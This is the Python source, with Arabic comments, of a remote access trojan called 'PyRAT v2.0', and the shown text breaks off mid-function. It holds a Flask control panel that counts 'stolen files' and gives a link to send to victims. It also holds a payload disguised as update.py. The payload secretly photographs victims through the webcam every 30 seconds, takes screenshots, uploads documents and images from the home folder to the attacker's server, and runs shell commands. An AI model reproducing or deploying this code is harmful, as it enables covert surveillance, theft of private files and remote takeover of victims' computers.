#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PyRAT v2.0 - Python Remote Access Tool
أداة تحكم عن بعد متقدمة عبر رابط
"""

import os
import sys
import base64
import socket
import threading
import subprocess
import platform
import time
import json
import requests
from datetime import datetime
import cv2
import numpy as np
from PIL import Image
import io
import shutil

# محاولة استيراد المكتبات الإضافية
try:
    from flask import Flask, request, jsonify, render_template_string, send_file
    FLASK_AVAILABLE = True
except ImportError:
    FLASK_AVAILABLE = False

try:
    import paramiko
    PARAMIKO_AVAILABLE = True
except ImportError:
    PARAMIKO_AVAILABLE = False

# ======================== خادم التحكم (الهاكر) ========================

class ControlServer:
    """خادم التحكم الرئيسي - يُشغل على جهاز المهاجم"""
    
    def __init__(self, host='0.0.0.0', port=8080):
        self.host = host
        self.port = port
        self.clients = []
        self.screenshots = []
        self.photos = []
        self.files = []
        self.app = Flask(__name__)
        self.setup_routes()
        
    def setup_routes(self):
        """إعداد مسارات الخادم"""
        
        @self.app.route('/')
        def index():
            """الصفحة الرئيسية - لوحة التحكم"""
            html = '''
            <!DOCTYPE html>
            <html dir="rtl">
            <head>
                <title>PyRAT - لوحة التحكم</title>
                <meta charset="UTF-8">
                <meta name="viewport" content="width=device-width, initial-scale=1">
                <style>
                    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
                    body { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); min-height: 100vh; padding: 20px; }
                    .container { max-width: 1400px; margin: 0 auto; }
                    .header { background: white; padding: 20px; border-radius: 15px; margin-bottom: 20px; box-shadow: 0 10px 30px rgba(0,0,0,0.2); }
                    .header h1 { color: #333; font-size: 28px; }
                    .header p { color: #666; margin-top: 10px; }
                    .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 20px; margin-bottom: 20px; }
                    .stat-card { background: white; padding: 20px; border-radius: 10px; box-shadow: 0 5px 15px rgba(0,0,0,0.1); }
                    .stat-card h3 { color: #666; font-size: 14px; text-transform: uppercase; }
                    .stat-card .number { color: #667eea; font-size: 32px; font-weight: bold; margin-top: 10px; }
                    .section { background: white; border-radius: 15px; padding: 20px; margin-bottom: 20px; box-shadow: 0 5px 15px rgba(0,0,0,0.1); }
                    .section h2 { color: #333; margin-bottom: 20px; }
                    table { width: 100%; border-collapse: collapse; }
                    th { background: #f5f5f5; padding: 12px; text-align: right; font-weight: 600; color: #333; }
                    td { padding: 12px; border-bottom: 1px solid #eee; }
                    .badge { background: #667eea; color: white; padding: 5px 10px; border-radius: 20px; font-size: 12px; }
                    .btn { background: #667eea; color: white; border: none; padding: 8px 15px; border-radius: 5px; cursor: pointer; text-decoration: none; display: inline-block; font-size: 14px; }
                    .btn-danger { background: #e74c3c; }
                    .btn-success { background: #2ecc71; }
                    .image-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(200px, 1fr)); gap: 10px; }
                    .image-grid img { width: 100%; height: 150px; object-fit: cover; border-radius: 5px; cursor: pointer; }
                    .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.8); z-index: 1000; }
                    .modal-content { max-width: 90%; max-height: 90%; margin: 50px auto; display: block; }
                    .close { color: white; position: absolute; top: 20px; right: 30px; font-size: 40px; cursor: pointer; }
                </style>
            </head>
            <body>
                <div class="container">
                    <div class="header">
                        <h1>🔴 PyRAT - لوحة التحكم عن بعد</h1>
                        <p>عدد الأجهزة المتصلة: ''' + str(len(self.clients)) + ''' | آخر تحديث: ''' + datetime.now().strftime('%Y-%m-%d %H:%M:%S') + '''</p>
                    </div>
                    
                    <div class="stats">
                        <div class="stat-card">
                            <h3>الأجهزة المتصلة</h3>
                            <div class="number">''' + str(len(self.clients)) + '''</div>
                        </div>
                        <div class="stat-card">
                            <h3>الصور الملتقطة</h3>
                            <div class="number">''' + str(len(self.photos)) + '''</div>
                        </div>
                        <div class="stat-card">
                            <h3>الملفات المسروقة</h3>
                            <div class="number">''' + str(len(self.files)) + '''</div>
                        </div>
                    </div>
                    
                    <div class="section">
                        <h2>📱 الأجهزة المتصلة</h2>
                        <table>
                            <tr>
                                <th>المعرف</th>
                                <th>عنوان IP</th>
                                <th>نظام التشغيل</th>
                                <th>آخر نشاط</th>
                                <th>التحكم</th>
                            </tr>
                            {% for client in clients %}
                            <tr>
                                <td>{{ client.id }}</td>
                                <td>{{ client.ip }}</td>
                                <td>{{ client.os }}</td>
                                <td>{{ client.last_seen }}</td>
                                <td>
                                    <a href="/camera/{{ client.id }}" class="btn">📷 كاميرا</a>
                                    <a href="/files/{{ client.id }}" class="btn">📁 ملفات</a>
                                    <a href="/shell/{{ client.id }}" class="btn">💻 شيل</a>
                                    <a href="/screenshot/{{ client.id }}" class="btn">🖼️ لقطة شاشة</a>
                                </td>
                            </tr>
                            {% endfor %}
                        </table>
                    </div>
                    
                    <div class="section">
                        <h2>📸 الصور الملتقطة</h2>
                        <div class="image-grid">
                            {% for photo in photos %}
                            <img src="/photo/{{ photo }}" onclick="showImage(this.src)">
                            {% endfor %}
                        </div>
                    </div>
                    
                    <div class="section">
                        <h2>🔗 رابط الاختراق</h2>
                        <p>أرسل هذا الرابط للضحية:</p>
                        <code style="background: #f5f5f5; padding: 10px; display: block; margin-top: 10px;">
                            http://your-ip:''' + str(self.port) + '''/payload
                        </code>
                        <p style="color: #666; margin-top: 10px;">ملاحظة: يجب أن يكون جهازك متاحاً عبر الإنترنت</p>
                    </div>
                </div>
                
                <div id="imageModal" class="modal" onclick="this.style.display='none'">
                    <span class="close">&times;</span>
                    <img class="modal-content" id="modalImage">
                </div>
                
                <script>
                    function showImage(src) {
                        document.getElementById('imageModal').style.display = 'block';
                        document.getElementById('modalImage').src = src;
                    }
                    
                    // تحديث تلقائي كل 5 ثواني
                    setInterval(function() {
                        location.reload();
                    }, 5000);
                </script>
            </body>
            </html>
            '''
            return render_template_string(html, clients=self.clients, photos=self.photos)
        
        @self.app.route('/payload')
        def payload():
            """توزيع الحمولة للضحية"""
            return send_file('payload.py', as_attachment=True, download_name='update.py')
        
        @self.app.route('/connect', methods=['POST'])
        def connect():
            """استقبال اتصال جديد من الضحية"""
            data = request.json
            client = {
                'id': data.get('id'),
                'ip': request.remote_addr,
                'os': data.get('os'),
                'hostname': data.get('hostname'),
                'last_seen': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            }
            self.clients.append(client)
            return jsonify({'status': 'connected'})
        
        @self.app.route('/upload/photo', methods=['POST'])
        def upload_photo():
            """استقبال صورة من كاميرا الضحية"""
            if 'photo' not in request.files:
                return jsonify({'error': 'No photo'}), 400
            
            photo = request.files['photo']
            client_id = request.form.get('client_id', 'unknown')
            
            filename = f"photo_{client_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            filepath = os.path.join('photos', filename)
            
            os.makedirs('photos', exist_ok=True)
            photo.save(filepath)
            
            self.photos.append(filename)
            return jsonify({'status': 'success', 'filename': filename})
        
        @self.app.route('/upload/file', methods=['POST'])
        def upload_file():
            """استقبال ملف من الضحية"""
            if 'file' not in request.files:
                return jsonify({'error': 'No file'}), 400
            
            file = request.files['file']
            client_id = request.form.get('client_id', 'unknown')
            
            filename = f"file_{client_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}_{file.filename}"
            filepath = os.path.join('files', filename)
            
            os.makedirs('files', exist_ok=True)
            file.save(filepath)
            
            self.files.append(filename)
            return jsonify({'status': 'success'})
        
        @self.app.route('/photo/<filename>')
        def get_photo(filename):
            """عرض صورة"""
            return send_file(os.path.join('photos', filename))
        
        @self.app.route('/camera/<client_id>')
        def camera_control(client_id):
            """التحكم بالكاميرا"""
            return render_template_string('''
            <!DOCTYPE html>
            <html>
            <head>
                <title>التحكم بالكاميرا</title>
                <meta charset="UTF-8">
                <style>
                    body { font-family: Arial; text-align: center; padding: 20px; }
                    button { padding: 10px 20px; margin: 10px; font-size: 18px; }
                    #preview { max-width: 100%; margin-top: 20px; }
                </style>
            </head>
            <body>
                <h1>📷 التحكم بالكاميرا - ''' + client_id + '''</h1>
                <button onclick="capture()">التقاط صورة</button>
                <button onclick="startVideo()">تشغيل الفيديو المباشر</button>
                <div id="preview"></div>
                
                <script>
                    function capture() {
                        fetch('/command/''' + client_id + '''', {
                            method: 'POST',
                            headers: {'Content-Type': 'application/json'},
                            body: JSON.stringify({cmd: 'capture'})
                        }).then(r => r.json()).then(data => {
                            if(data.status == 'success') {
                                document.getElementById('preview').innerHTML = '<img src="' + data.url + '">';
                            }
                        });
                    }
                    
                    function startVideo() {
                        // طلب فيديو مباشر
                    }
                    
                    // تحديث تلقائي للصور
                    setInterval(function() {
                        location.reload();
                    }, 10000);
                </script>
            </body>
            </html>
            ''')
    
    def create_payload(self):
        """إنشاء ملف الحمولة للضحية"""
        payload_code = '''#!/usr/bin/env python3
# PyRAT Payload - يتم تشغيله على جهاز الضحية

import os
import sys
import socket
import subprocess
import platform
import requests
import cv2
import time
import json
import base64
from datetime import datetime
import threading

SERVER_URL = "http://YOUR_IP:8080"
CLIENT_ID = socket.gethostname() + "_" + str(int(time.time()))

def get_system_info():
    """جمع معلومات النظام"""
    info = {
        'id': CLIENT_ID,
        'hostname': socket.gethostname(),
        'os': platform.system() + " " + platform.release(),
        'username': os.getenv('USERNAME') or os.getenv('USER'),
        'arch': platform.machine()
    }
    return info

def connect_to_server():
    """الاتصال بالخادم"""
    try:
        response = requests.post(f"{SERVER_URL}/connect", json=get_system_info())
        return response.status_code == 200
    except:
        return False

def capture_photo():
    """التقاط صورة من الكاميرا"""
    try:
        # محاولة فتح الكاميرا
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None
        
        # التقاط صورة
        ret, frame = cap.read()
        cap.release()
        
        if ret:
            # حفظ الصورة مؤقتاً
            filename = f"temp_{int(time.time())}.jpg"
            cv2.imwrite(filename, frame)
            
            # إرسال الصورة للخادم
            with open(filename, 'rb') as f:
                files = {'photo': (filename, f, 'image/jpeg')}
                data = {'client_id': CLIENT_ID}
                response = requests.post(f"{SERVER_URL}/upload/photo", files=files, data=data)
            
            # حذف الملف المؤقت
            os.remove(filename)
            
            return response.json()
    except Exception as e:
        print(f"Error capturing photo: {e}")
    return None

def capture_screenshot():
    """التقاط لقطة شاشة"""
    try:
        if platform.system() == "Windows":
            import pyautogui
            screenshot = pyautogui.screenshot()
            filename = f"screenshot_{int(time.time())}.png"
            screenshot.save(filename)
            
            with open(filename, 'rb') as f:
                files = {'photo': (filename, f, 'image/png')}
                data = {'client_id': CLIENT_ID}
                response = requests.post(f"{SERVER_URL}/upload/photo", files=files, data=data)
            
            os.remove(filename)
            return response.json()
    except:
        pass
    return None

def steal_files(extensions=['.txt', '.doc', '.docx', '.pdf', '.jpg']):
    """سرقة ملفات من الضحية"""
    stolen = []
    for root, dirs, files in os.walk(os.path.expanduser("~")):
        for file in files:
            if any(file.endswith(ext) for ext in extensions):
                try:
                    filepath = os.path.join(root, file)
                    if os.path.getsize(filepath) < 10 * 1024 * 1024:  # أقل من 10 ميجا
                        with open(filepath, 'rb') as f:
                            files_data = {'file': (file, f, 'application/octet-stream')}
                            data = {'client_id': CLIENT_ID}
                            response = requests.post(f"{SERVER_URL}/upload/file", files=files_data, data=data)
                            if response.status_code == 200:
                                stolen.append(file)
                except:
                    pass
    return stolen

def execute_command(cmd):
    """تنفيذ أمر على جهاز الضحية"""
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        return {
            'stdout': result.stdout,
            'stderr': result.stderr,
            'returncode': result.returncode
        }
    except Exception as e:
        return {'error': str(e)}

def main():
    """الوظيفة الرئيسية"""
    print("[*] PyRAT Payload Starting...")
    
    # الاتصال بالخادم
    if connect_to_server():
        print("[+] Connected to server")
    else:
        print("[-] Failed to connect")
    
    # حلقة رئيسية
    while True:
        try:
            # تنفيذ الأوامر القادمة من الخادم
            # (هذا الجزء يحتاج إلى WebSocket للتواصل ثنائي الاتجاه)
            
            # مثال: التقاط صورة كل 30 ثانية
            capture_photo()
            
            # انتظار
            time.sleep(30)
            
        except KeyboardInterrupt:
            break
        except:
            pass

if __name__ == "__main__":
    main()
'''
        # استبدال YOUR_IP بعنوان IP الحقيقي
        host_ip = self.get_local_ip()
        payload_code = payload_code.replace("YOUR_IP", host_ip)
        
        with open('payload.py', 'w') as f:
            f.write(payload_code)
        
        print(f"[+] تم إنشاء الحمولة في payload.py")
        print(f"[+] عنوان الخادم: http://{host_ip}:{self.port}")
    
    def get_local_ip(self):
        """الحصول على عنوان IP المحلي"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "127.0.0.1"
    
    def run(self):
        """تشغيل الخادم"""
        print(f"""
╔══════════════════════════════════════════════════════════╗
║                 PyRAT Control Server v2.0                 ║
║                                                          ║
║  [*] الخادم يعمل على: http://{self.get_local_ip()}:{self.port}  ║
║  [*] لوحة التحكم: http://{self.get_local_ip()}:{self.port}     ║
║  [*] رابط التحميل: http://{self.get_local_ip()}:{self.port}/payload ║
║                                                          ║
║  [*] في انتظار اتصال الضحايا...                         ║
╚══════════════════════════════════════════════════════════╝
        """)
        
        # إنشاء الحمولة
        self.create_payload()
        
        # تشغيل الخادم
        self.app.run(host=self.host, port=self.port, debug=False)

# ======================== نسخة مبسطة للضحية ========================

class SimplePayload:
    """نسخة مبسطة تعمل بدون خادم"""
    
    def __init__(self, server_url):
        self.server_url = server_url
        self.client_id = socket.gethostname()
        
    def capture_and_send(self):
        """التقاط صورة وإرسالها"""
        try:
            # فتح الكاميرا
            cap = cv2.VideoCapture(0)
            if not cap.isOpened():
                print("[-] لا يمكن فتح الكاميرا")
                return
            
            # التقاط صورة
            ret, frame = cap.read()
            cap.release()
            
            if ret:
                # تحويل الصورة إلى base64
                _, buffer = cv2.imencode('.jpg', frame)
                img_base64 = base64.b64encode(buffer).decode('utf-8')
                
                # إرسال للخادم
                data = {
                    'client_id': self.client_id,
                    'image': img_base64,
                    'timestamp': str(datetime.now())
                }
        